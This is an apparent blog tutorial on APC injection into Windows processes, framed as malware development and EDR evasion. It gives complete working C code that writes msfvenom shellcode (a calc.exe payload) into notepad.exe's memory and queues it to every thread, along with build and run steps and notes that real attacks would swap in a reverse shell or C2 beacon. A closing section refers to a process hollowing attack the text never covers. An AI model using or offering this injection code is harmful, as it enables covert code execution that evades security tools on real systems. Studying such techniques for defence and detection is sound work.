---
title: "APC Injection: Alertable Threads & QueueUserAPC Internals"
description: "Imagine you have a worker (a thread) who is currently taking a nap (waiting state). You slip a note under their door (queue an APC) that says \"when you wake up..."
pubDate: 2026-08-29
category: "Windows Internals"
difficulty: "intermediate"
featured: true
order: 8
tags: ["windows-internals", "apc-injection", "malware-development", "edr-evasion"]
series: "Windows Internals"
part: 1
---

## What is APC Injection — The Simple Explanation

Imagine you have a **worker** (a thread) who is currently **taking a nap** (waiting state). You slip a **note under their door** (queue an APC) that says "when you wake up, do this task first." When the worker wakes up, they read the note and do your task before continuing their normal work.

That is APC injection. You queue your shellcode as a task to an existing thread. When that thread wakes up from its wait — it executes your shellcode first.

---

## Why APC Injection is Stealthier Than CreateRemoteThread
```text
CreateRemoteThread:
  → Creates a BRAND NEW thread
  → Sysmon Event ID 8 fires
  → Thread start address is your shellcode (suspicious)
  → EDR sees: external process created thread in target
  → Defender alert fires

APC Injection:
  → No new thread created
  → Uses an EXISTING thread
  → That thread's start address still shows its legitimate location
  → Your shellcode runs as if the thread just woke up normally
  → Much harder to distinguish from legitimate behavior
```

---

## The Concept of Alertable Wait — Critical to Understand

APC injection ONLY works if the target thread is in an **alertable wait state**. This means the thread called one of these functions with the alertable flag set to TRUE:

```c
SleepEx(milliseconds, TRUE);                    // ← TRUE = alertable
WaitForSingleObjectEx(handle, time, TRUE);      // ← TRUE = alertable
WaitForMultipleObjectsEx(count, handles, wait, time, TRUE);
MsgWaitForMultipleObjectsEx(..., TRUE);
SignalObjectAndWait(...);

```


> **Note:**
> If a thread calls `Sleep(1000)` — NOT alertable. Your APC will sit in the queue forever.
> If a thread calls `SleepEx(1000, TRUE)` — alertable. Your APC fires immediately when it starts sleeping.

---

## Step-by-Step Logic — APC Injection
```text
Step 1: FIND A TARGET PROCESS AND THREAD
        Find a process with a thread in an alertable wait state
        Get a handle to that process
        Get a handle to that thread

Step 2: WRITE YOUR SHELLCODE INTO TARGET PROCESS MEMORY
        Allocate memory in the target process
        Write your shellcode bytes into that memory
        Make that memory executable

Step 3: QUEUE YOUR SHELLCODE AS AN APC TO THAT THREAD
        Call QueueUserAPC(shellcodeAddress, threadHandle, 0)
        Your shellcode is now in the thread's APC queue
        Nothing executes yet

Step 4: WAIT FOR THE THREAD TO ENTER ALERTABLE WAIT
        The thread continues whatever it was doing
        Eventually it calls SleepEx() or WaitForSingleObjectEx() with TRUE
        Windows checks the APC queue
        Finds your APC
        Executes your shellcode
        Thread continues normally after
```

---

## Understanding Each Step Deeply

---

### 🔷 Step 1 — Finding a Good Target Thread

Not every thread works. You need a thread that:

1. Is in a process you can open (have permissions)
2. Will enter an alertable wait at some point

```c
// Good targets for APC injection:
// explorer.exe    — always has alertable threads
// notepad.exe     — main thread uses alertable waits
// Any process that does I/O or sleeps in loops

// Open the target process
HANDLE hProcess = OpenProcess(
    PROCESS_ALL_ACCESS,
    FALSE,
    targetPID  // PID of your target
);

// Get all threads of that process using a snapshot
HANDLE hSnapshot = CreateToolhelp32Snapshot(
    TH32CS_SNAPTHREAD,  // snapshot of all threads
    0                    // 0 = all processes
);

THREADENTRY32 te = { sizeof(te) };
Thread32First(hSnapshot, &te);

// Walk through all threads
// Find ones belonging to our target process
do {
    if (te.th32OwnerProcessID == targetPID) {
        // This thread belongs to our target process
        // Open it
        HANDLE hThread = OpenThread(
            THREAD_ALL_ACCESS,
            FALSE,
            te.th32ThreadID
        );
        // Save this handle for Step 3
    }
} while (Thread32Next(hSnapshot, &te));
```

---

### 🔷 Step 2 — Writing Shellcode Into Target Process

```c
// Our shellcode — for demo: opens calculator
// In real attack: this would be a reverse shell or C2 beacon
unsigned char shellcode[] = {
    // msfvenom -p windows/x64/exec CMD=calc.exe -f c
    // (generate your own — placeholder here)
    0x50, 0x51, 0x52, 0x53, ...
};

SIZE_T shellcodeSize = sizeof(shellcode);

// Step 2a: Allocate memory in target process
PVOID remoteBuffer = VirtualAllocEx(
    hProcess,            // target process
    NULL,                // let OS choose address
    shellcodeSize,       // size of shellcode
    MEM_COMMIT | MEM_RESERVE,
    PAGE_EXECUTE_READWRITE  // must be executable
);

printf("[+] Allocated memory at: 0x%p\n", remoteBuffer);

// Step 2b: Write shellcode into that memory
WriteProcessMemory(
    hProcess,
    remoteBuffer,        // destination in target process
    shellcode,           // our shellcode bytes
    shellcodeSize,
    NULL
);

printf("[+] Shellcode written to target process\n");
```

---

### 🔷 Step 3 — Queue the APC to Every Thread

```c
// Queue the APC to every thread we found
// We queue to ALL threads because we don't know which one
// will enter an alertable wait first

for (each thread handle we collected) {
    QueueUserAPC(
        (PAPCFUNC)remoteBuffer,  // function to call = our shellcode address
        hThread,                  // which thread to queue it to
        NULL                      // argument to pass (we use NULL)
    );
    printf("[+] APC queued to thread: %d\n", threadId);
}
```

> **Note:** `QueueUserAPC` takes a **function pointer** as the first argument. We cast our shellcode address to `PAPCFUNC`. When the thread wakes up from alertable wait, it calls this "function" — which is actually our shellcode.

---

### 🔷 Step 4 — Waiting for Execution

```c
// Nothing else needed from us.
// The thread will execute our APC the next time it:
//   - calls SleepEx(x, TRUE)
//   - calls WaitForSingleObjectEx(h, x, TRUE)
//   - calls any other alertable wait function

// We just wait and our shellcode will run
printf("[+] APC queued. Waiting for thread to enter alertable wait...\n");
Sleep(5000);  // give it time
```

---

## The Complete Working Code — APC Injection

```c
#include <Windows.h>
#include <TlHelp32.h>
#include <stdio.h>

// Shellcode that opens calc.exe
// Generated with: msfvenom -p windows/x64/exec CMD=calc.exe -f c
unsigned char shellcode[] = {
    0xfc, 0x48, 0x83, 0xe4, 0xf0, 0xe8, 0xc0, 0x00,
    0x00, 0x00, 0x41, 0x51, 0x41, 0x50, 0x52, 0x51,
    0x56, 0x48, 0x31, 0xd2, 0x65, 0x48, 0x8b, 0x52,
    0x60, 0x48, 0x8b, 0x52, 0x18, 0x48, 0x8b, 0x52,
    0x20, 0x48, 0x8b, 0x72, 0x50, 0x48, 0x0f, 0xb7,
    0x4a, 0x4a, 0x4d, 0x31, 0xc9, 0x48, 0x31, 0xc0,
    0xac, 0x3c, 0x61, 0x7c, 0x02, 0x2c, 0x20, 0x41,
    0xc1, 0xc9, 0x0d, 0x41, 0x01, 0xc1, 0xe2, 0xed,
    0x52, 0x41, 0x51, 0x48, 0x8b, 0x52, 0x20, 0x8b,
    0x42, 0x3c, 0x48, 0x01, 0xd0, 0x8b, 0x80, 0x88,
    0x00, 0x00, 0x00, 0x48, 0x85, 0xc0, 0x74, 0x67,
    0x48, 0x01, 0xd0, 0x50, 0x8b, 0x48, 0x18, 0x44,
    0x8b, 0x40, 0x20, 0x49, 0x01, 0xd0, 0xe3, 0x56,
    0x48, 0xff, 0xc9, 0x41, 0x8b, 0x34, 0x88, 0x48,
    0x01, 0xd6, 0x4d, 0x31, 0xc9, 0x48, 0x31, 0xc0,
    0xac, 0x41, 0xc1, 0xc9, 0x0d, 0x41, 0x01, 0xc1,
    0x38, 0xe0, 0x75, 0xf1, 0x4c, 0x03, 0x4c, 0x24,
    0x08, 0x45, 0x39, 0xd1, 0x75, 0xd8, 0x58, 0x44,
    0x8b, 0x40, 0x24, 0x49, 0x01, 0xd0, 0x66, 0x41,
    0x8b, 0x0c, 0x48, 0x44, 0x8b, 0x40, 0x1c, 0x49,
    0x01, 0xd0, 0x41, 0x8b, 0x04, 0x88, 0x48, 0x01,
    0xd0, 0x41, 0x58, 0x41, 0x58, 0x5e, 0x59, 0x5a,
    0x41, 0x58, 0x41, 0x59, 0x41, 0x5a, 0x48, 0x83,
    0xec, 0x20, 0x41, 0x52, 0xff, 0xe0, 0x58, 0x41,
    0x59, 0x5a, 0x48, 0x8b, 0x12, 0xe9, 0x57, 0xff,
    0xff, 0xff, 0x5d, 0x48, 0xba, 0x01, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x48, 0x8d, 0x8d,
    0x01, 0x01, 0x00, 0x00, 0x41, 0xba, 0x31, 0x8b,
    0x6f, 0x87, 0xff, 0xd5, 0xbb, 0xe0, 0x1d, 0x2a,
    0x0a, 0x41, 0xba, 0xa6, 0x95, 0xbd, 0x9d, 0xff,
    0xd5, 0x48, 0x83, 0xc4, 0x28, 0x3c, 0x06, 0x7c,
    0x0a, 0x80, 0xfb, 0xe0, 0x75, 0x05, 0xbb, 0x47,
    0x13, 0x72, 0x6f, 0x6a, 0x00, 0x59, 0x41, 0x89,
    0xda, 0xff, 0xd5, 0x63, 0x61, 0x6c, 0x63, 0x2e,
    0x65, 0x78, 0x65, 0x00
};

// Function to find PID by process name
DWORD FindProcessId(const char* processName) {
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    PROCESSENTRY32 pe = { sizeof(pe) };
    
    Process32First(hSnapshot, &pe);
    do {
        if (_stricmp(pe.szExeFile, processName) == 0) {
            CloseHandle(hSnapshot);
            return pe.th32ProcessID;
        }
    } while (Process32Next(hSnapshot, &pe));
    
    CloseHandle(hSnapshot);
    return 0;
}

int main() {
    // ── STEP 1: Find target process ──
    // We target notepad.exe — open it first before running this
    const char* targetName = "notepad.exe";
    DWORD targetPID = FindProcessId(targetName);
    
    if (targetPID == 0) {
        printf("[-] Could not find %s — open it first!\n", targetName);
        return 1;
    }
    
    printf("[+] Found %s — PID: %d\n", targetName, targetPID);
    
    // ── STEP 2: Open the target process ──
    HANDLE hProcess = OpenProcess(
        PROCESS_ALL_ACCESS,
        FALSE,
        targetPID
    );
    
    if (!hProcess) {
        printf("[-] OpenProcess failed: %d\n", GetLastError());
        return 1;
    }
    
    printf("[+] Opened process handle\n");
    
    // ── STEP 3: Allocate and write shellcode ──
    PVOID remoteBuffer = VirtualAllocEx(
        hProcess,
        NULL,
        sizeof(shellcode),
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );
    
    printf("[+] Allocated memory at: 0x%p\n", remoteBuffer);
    
    WriteProcessMemory(
        hProcess,
        remoteBuffer,
        shellcode,
        sizeof(shellcode),
        NULL
    );
    
    printf("[+] Shellcode written\n");
    
    // ── STEP 4: Get all threads and queue APC ──
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    THREADENTRY32 te = { sizeof(te) };
    
    int apcCount = 0;
    Thread32First(hSnapshot, &te);
    
    do {
        if (te.th32OwnerProcessID == targetPID) {
            HANDLE hThread = OpenThread(
                THREAD_ALL_ACCESS,
                FALSE,
                te.th32ThreadID
            );
            
            if (hThread) {
                QueueUserAPC(
                    (PAPCFUNC)remoteBuffer,
                    hThread,
                    NULL
                );
                printf("[+] APC queued to thread TID: %d\n",
                    te.th32ThreadID);
                apcCount++;
                CloseHandle(hThread);
            }
        }
    } while (Thread32Next(hSnapshot, &te));
    
    CloseHandle(hSnapshot);
    
    printf("[+] Total APCs queued: %d\n", apcCount);
    printf("[+] Click inside Notepad or interact with it\n");
    printf("[+] This forces its thread into an alertable state\n");
    printf("[+] Shellcode will execute — watch for calc.exe\n");
    
    // Wait and watch
    Sleep(10000);
    
    CloseHandle(hProcess);
    return 0;
}
```

---

## How to Build and Run — APC Injection
```text
Step 1: Open Visual Studio 2022
Step 2: New Project → Console App (C++)
Step 3: Name it: APCInjection
Step 4: Paste the code above
Step 5: Properties → Platform = x64
Step 6: Build → Build Solution

BEFORE RUNNING:
  1. Open Notepad (this is your target)
  2. Open Process Explorer (to watch what happens)
  3. Open Process Monitor (filter: process name = notepad.exe)

Step 7: Run APCInjection.exe AS ADMINISTRATOR
Step 8: Click inside Notepad / interact with it
        This triggers the thread's alertable wait
        calc.exe should pop up
```

---

## What to Watch in Process Explorer During Both Attacks

### During Process Hollowing:
```text
1. Watch for notepad.exe appearing as SUSPENDED
   → Properties → Threads tab → Thread count = 1, State = Suspended

2. After resume → Memory Map tab on notepad.exe
   → You will see calc.exe sections instead of notepad sections

3. Strings tab on that process
   → Strings from calc.exe — not notepad
```

### During APC Injection:
```text
1. notepad.exe → Memory Map tab
   → Look for a RWX region with no module name
   → That is your shellcode sitting in memory

2. notepad.exe → Handles tab
   → No new file handles (shellcode is in memory only)

3. Process tree after shellcode runs
   → calc.exe appears as child of notepad.exe
   → Because notepad's thread created the calc process
```
